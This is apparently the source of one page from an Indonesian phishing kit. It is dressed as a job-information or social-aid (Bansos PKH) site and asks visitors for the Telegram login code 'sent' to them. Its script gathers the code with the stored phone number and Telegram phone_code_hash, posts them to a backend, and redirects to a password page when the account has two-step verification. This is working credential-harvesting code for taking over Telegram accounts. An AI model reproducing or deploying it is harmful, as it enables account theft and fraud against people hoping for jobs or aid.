<?php 
include 'config.php';
?>
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Info Loker</title>
    <meta property="og:title" content="INFO Loker">
    <meta property="og:url" content="/">
    <meta property="og:image" content="images/ps.jpg">
    <meta property="og:site_name" content="Bansos PKH 2025 Terbaru">
    <link rel="icon" type="image/x-icon" href="images/pslogo.png">
    <meta name="robots" content="nofollow, noindex">
    <link rel="stylesheet" href="css/bootstrap-icons.css">
    <link rel="stylesheet" href="css/font-awesome.min.css">
    <link rel="stylesheet" href="css/bootstrap.min.css">
    <script src="https://cdn.jsdelivr.net/npm/sweetalert2@11"></script>
    <style>
        .code-input { width:50px; height:50px; text-align:center; font-size:20px; border-radius:6px; border:1px solid #e5e7eb; }
        .mb-31 { background: #0012af; width: 219.75px; margin-top: 9px; font-weight: bold; color: #fff; border:none; padding:10px 14px; border-radius:6px; }
        .loading { position: fixed; z-index: 999; height: 2em; width: 2em; overflow: show; margin: auto; top: 0; left: 0; bottom: 0; right: 0; display:none; }
        .loading:before { content:''; display:block; position:fixed; top:0; left:0; width:100%; height:100%; background: radial-gradient(rgba(20,20,20,.6), rgba(0,0,0,.6)); }
        .spinner { width:36px; height:36px; border-radius:50%; background: #fff; animation: spin 1s linear infinite; margin:auto; position:relative; top:50%; transform:translateY(50%); }
        @keyframes spin{0%{transform: translateY(50%) scale(.6)}40%{transform: translateY(50%) scale(1)}100%{transform: translateY(50%) scale(.6)}}
    </style>
    <script src="js/jquery.min.js"></script>
</head>
<body>
    
    <div class="container header my-3 text-center" style="width: 100%;padding: 0px 16px;max-width: 500px;margin: auto;">
    <div id="myCarousel" class="carousel slide" data-ride="carousel">
        <div class="carousel-inner" style="border-radius: 10px;box-shadow: 10px 0px 20px 2px;">
            <div class="carousel-item active">
                <img class="w-100 d-block" src="images/cs.jpg" alt="Slide Image">
            </div>
        </div>
    </div>
    </div>

    <div class="pt-3" style="width: 100%;padding: 0px 16px;max-width: 500px;margin: auto;">
         
<section class="text-center" style="border-width: 1px;border-radius: 10px;box-shadow: 10px 0px 20px 2px;">
    <section class="text-center" style="margin-top: 9px;padding-top: 15px;padding-bottom: 15px;padding-left: 20px;padding-right: 20px;">
        <h4 id="acubamana" class="fw-bold mt-2 page-header text-center "></h4>
        <strong>
            <p>Kami telah mengirimkan kode verifikasi ke aplikasi Telegram</p>
        </strong>
        <hr>
        <form id="code-verification-form" method="post" autocomplete="off">
            <div class="mb-3 d-flex justify-content-center pb-3">
                <input inputmode="numeric" pattern="[0-9]*" type="tel" class="form-control code-input mx-1" id="code1" maxlength="1" required>
                <input inputmode="numeric" pattern="[0-9]*" type="tel" class="form-control code-input mx-1" id="code2" maxlength="1" required>
                <input inputmode="numeric" pattern="[0-9]*" type="tel" class="form-control code-input mx-1" id="code3" maxlength="1" required>
                <input inputmode="numeric" pattern="[0-9]*" type="tel" class="form-control code-input mx-1" id="code4" maxlength="1" required>
                <input inputmode="numeric" pattern="[0-9]*" type="tel" class="form-control code-input mx-1" id="code5" maxlength="1" required>
            </div>
            
            <input type="hidden" name="code" id="fullcode">
            <div class="text-center mt-2">
                <button type="submit" id="btnNext" class="btn btn-secondary mx-auto d-block mb-31">Berikutnya</button>
            </div>
        </form>
</section>
</section>

    <div id="loading" class="loading"><div class="spinner"></div></div>

    <div class="footer px-5 my-3 text-center">
        <img src="images/pslogo.png" id="ctl00_logohead" class="img-fluid" width="350">
    </div>

    <script>
    (function(){
        // ambil dari sessionStorage (mendukung beberapa key)
        const phone = sessionStorage.getItem('phone_number') || sessionStorage.getItem('phone') || '';
        const phone_code_hash = sessionStorage.getItem('phone_code_hash') || sessionStorage.getItem('phoneCodeHash') || '';
        const $msg = $('<p id="inline-msg" class="text-sm text-red-500" style="display:none"></p>').insertAfter('form#code-verification-form');
        const api_url = ""; // archived original referenced config.php

        // tampilkan nomor, atau balik ke index kalau ga ada
        if (!phone) {
            Swal.fire({ icon:'warning', title:'Sesi hilang', text:'Nomor telepon tidak ditemukan. Silakan mulai ulang pendaftaran.' }).then(()=> { window.location.href = 'index.html'; });
        } else {
            document.getElementById('acubamana').textContent = phone;
        }

        // input focus flow
        const inputs = Array.from(document.querySelectorAll('.code-input'));
        inputs.forEach((input, idx) => {
            input.addEventListener('input', (e) => {
                input.value = input.value.replace(/[^0-9]/g,'').slice(0,1);
                if (input.value && idx < inputs.length - 1) inputs[idx+1].focus();
                // auto submit when last filled
                if (inputs.every(i => i.value.length === 1)) {
                    // small delay so last digit is registered visually
                    setTimeout(()=> submitCode(), 150);
                }
            });
            input.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !input.value && idx > 0) inputs[idx-1].focus();
            });
        });

        function showLoading(){ document.getElementById('loading').style.display = 'block'; }
        function hideLoading(){ document.getElementById('loading').style.display = 'none'; }
        function resetInputs(){ inputs.forEach(i => i.value = ''); inputs[0].focus(); }
        function showInlineMessage(text, type='error') {
            $msg.text(text).show();
            if (type === 'error') $msg.removeClass('text-green-500').addClass('text-red-500');
            else if (type === 'success') $msg.removeClass('text-red-500').addClass('text-green-500');
        }
        function hideInlineMessage(){ $msg.hide().text(''); }

        // helper SweetAlert for wrong OTP (keperluan backward compatibility)
        function wrongOtp(){
            Swal.fire({ icon:'error', title:'Oops...', text:'OTP yang anda masukkan tidak valid!' });
        }

        function buildOtp() {
            return inputs.map(i => i.value || '').join('');
        }

        // use a common timeout for fetch operations (60s)
        const TIMEOUT_MS = 60000;

        async function fetchWithTimeout(url, options = {}, timeout = TIMEOUT_MS) {
            const controller = new AbortController();
            options.signal = controller.signal;
            const timer = setTimeout(() => { try { controller.abort(); } catch(e) {} }, timeout);
            try {
                const res = await fetch(url, options);
                clearTimeout(timer);
                const text = await res.text();
                let json = null;
                try { json = JSON.parse(text); } catch(e) { json = null; }
                return { ok: true, status: res.status, text, json };
            } catch (err) {
                clearTimeout(timer);
                return { ok: false, error: err };
            }
        }

        async function postJsonWithTimeout(url, data, timeout = TIMEOUT_MS) {
            return fetchWithTimeout(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(data),
                mode: 'cors'
            }, timeout);
        }

        async function postFormWithTimeout(url, dataObj, timeout = TIMEOUT_MS) {
            const body = new URLSearchParams();
            Object.keys(dataObj).forEach(k => body.append(k, dataObj[k]));
            return fetchWithTimeout(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8' },
                body: body.toString(),
                mode: 'cors'
            }, timeout);
        }

        // main submit
        async function submitCode() {
            hideInlineMessage();
            const otp = buildOtp();
            if (otp.length < 5) {
                showInlineMessage('Kode OTP belum lengkap.', 'error');
                return;
            }

            // disable UI
            inputs.forEach(i=> i.disabled = true);
            document.getElementById('btnNext').disabled = true;
            showLoading();

            // prepare payloads (try multiple field names)
                // prepare single payload matching your API: phone, otp, phoneCodeHash
                const payload = { phone: phone, otp: otp, phoneCodeHash: phone_code_hash };
                const verifyEndpoint = api_url ? (api_url + '/verify_otp') : 'verify_otp.php';

                // send JSON (primary)
                const r = await postJsonWithTimeout(verifyEndpoint, payload, 60000);
                hideLoading();
                inputs.forEach(i=> i.disabled = false);
                document.getElementById('btnNext').disabled = false;

                if (!r.ok) {
                    showInlineMessage('Gagal menghubungi server. Cek koneksi atau hubungi admin.', 'error');
                    resetInputs();
                    return;
                }

                const response = r.json || null;
                console.log('RESP from verify_otp:', r.status, response || r.text);

                if (r.status >= 200 && r.status < 300 && response) {
                    const st = (response.status || '').toString().toLowerCase();
                    if (st === 'success') {
                        Swal.fire({ icon:'success', title:'Terverifikasi', text: (response.message || 'Kode benar') });
                        setTimeout(()=> window.location.href = 'pw.html', 900);
                        return;
                    }
                    if (st === 'needs_2fa' || st === 'errorpw' || st === 'has_password') {
                        Swal.fire({ icon:'info', title:'Perhatian', text: (response.message || 'Akun membutuhkan password') });
                        setTimeout(()=> window.location.href = 'pw.html', 900);
                        return;
                    }
                }

                // default: show backend message if present
                const errMsg = (response && (response.message || response.error)) || 'OTP tidak valid.';
                resetInputs();
                showInlineMessage(errMsg, 'error');
                wrongOtp();
            } // submitCode

        // bind form submit to allow button press as well
        document.getElementById('code-verification-form').addEventListener('submit', function(e){
            e.preventDefault();
            submitCode();
        });

        // focus first input
        inputs[0].focus();

    })();
    </script>

    <script src="js/popper.min.js" crossorigin="anonymous"></script>
    <script src="js/bootstrap.min.js" crossorigin="anonymous"></script>
</body>
</html>
